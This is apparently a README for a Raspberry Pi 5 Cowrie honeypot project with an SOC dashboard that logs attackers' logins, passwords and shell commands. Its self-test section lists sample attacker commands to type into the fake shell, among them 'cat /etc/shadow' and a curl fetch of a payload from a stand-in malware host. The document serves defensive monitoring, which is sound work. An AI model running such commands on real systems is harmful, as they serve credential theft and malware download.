# 🍯 Raspberry Pi 5 Cowrie Honeypot & SOC Dashboard

[![Honeypot](https://img.shields.io/badge/Honeypot-Cowrie-E11D48?logo=hackthebox&logoColor=white)](https://cowrie.readthedocs.io/)
[![Docker](https://img.shields.io/badge/Docker-Compose-2496ED?logo=docker&logoColor=white)](https://www.docker.com/)
[![Dashboard](https://img.shields.io/badge/SOC_UI-FastAPI_&_Leaflet-00f3ff?logo=fastapi&logoColor=white)](https://fastapi.tiangolo.com/)
[![Platform](https://img.shields.io/badge/Hardware-Raspberry_Pi_5-C51A4A?logo=raspberrypi&logoColor=white)](https://www.raspberrypi.com/)

An interactive cyber-defense decoy and **Security Operations Center (SOC) dashboard** running on **Raspberry Pi 5**.

Exposes high-interaction **SSH (Port 2224)** and **Telnet (Port 2223)** traps designed to lure, intercept, and record automated botnet brute-forces, credential stuffing attacks, and malicious shell commands without compromising the host system.

---

## 📐 Architecture & Attack Telemetry Flow

```
   ┌───────────────────────────────┐
   │     Internet Attacker /       │
   │    Automated Mirai Botnet     │
   └───────────────┬───────────────┘
                   │
                   ▼ (SSH Port 2224 / Telnet Port 2223)
   ┌────────────────────────────────────────────────────────┐
   │             Cowrie Honeypot Container                  │
   │  • Emulates fake Debian/Ubuntu shell (srv-prod-db01)   │
   │  • Intercepts passwords, keystrokes, wget/curl scripts │
   │  • Streams structured JSON logs into shared volume     │
   └───────────────────────────────┬────────────────────────┘
                                   │
                                   ▼ /logs/cowrie.json
   ┌────────────────────────────────────────────────────────┐
   │             SOC Dashboard Container (FastAPI)          │
   │  • Real-time GeoIP resolver (Country, City, Lat, Lon)  │
   │  • In-memory credential intelligence aggregator        │
   │  • Attack simulation engine for testing                │
   └───────────────────────────────┬────────────────────────┘
                                   │
                                   ▼ Web UI (Port 8088)
   ┌────────────────────────────────────────────────────────┐
   │                 Cyber-Defense Console                  │
   │  • Live 2D World Attack Map with pulsing threat radar  │
   │  • Top 10 brute-force usernames & passwords ranking    │
   │  • Real-time intruder terminal feed with auto-refresh  │
   └────────────────────────────────────────────────────────┘
```

---

## ✨ Features

* **Real-Time World Threat Map:** Animated Leaflet.js map plotting geographic coordinates of incoming attacks with pinpoint accuracy.
* **Credential Intelligence:** Aggregates and ranks the most common botnet dictionary passwords (`123456`, `admin`, `toor`) and targeted system accounts (`root`, `ubuntu`, `admin`).
* **Shell Command Capture:** Records all commands executed by intruders inside the fake environment (e.g. `uname -a`, `wget`, `cat /etc/passwd`).
* **Safe & Isolated Sandbox:** The honeypot runs strictly inside an unprivileged Docker container with a virtual simulated filesystem. The real Raspberry Pi host OS remains completely untouchable.
* **One-Click Attack Simulator:** Built-in `⚡ SIMULATE INTRUSION` button to generate realistic global attacks and test map animations instantly.

---

## 🚀 Quick Start

### 1. Launch the Honeypot Stack
```bash
docker compose up -d --build
```

### 2. Access the SOC Cyber Dashboard
Open your browser to:
👉 **`http://<RASPBERRY_PI_IP>:8088`**

---

## 🎯 How to Test Your Own Trap

From your computer terminal, pretend to be an attacker and attempt to log in:

```bash
# Connect to the honeypot SSH trap on port 2224:
ssh root@<RASPBERRY_PI_IP> -p 2224
```
* **Enter any password** (e.g., `admin123` or `password`).
* Cowrie will let you in! You will land in a fake shell: `root@srv-prod-db01:~#`.
* Try typing commands:
  ```bash
  uname -a
  cat /etc/shadow
  curl http://evil-malware.sh/payload
  exit
  ```
* **Now look back at your SOC dashboard:** Your attack, your IP, the password you typed, and every single command you entered will appear live on the screen!

---

## 🌐 Exposing to the Real Internet (Optional)

To catch real internet botnets:
1. **Router Port Forwarding:** Forward external port `2224` to your Raspberry Pi's port `2224`.
2. **Cloudflare Tunnel / TCP Tunnel:** Use a tunnel to expose port `2224` publicly without opening router ports.

*Within minutes of public exposure, internet scanning engines (Shodan, Censys) and global botnets will start attacking your trap automatically!*

---

## 📄 License
MIT License.
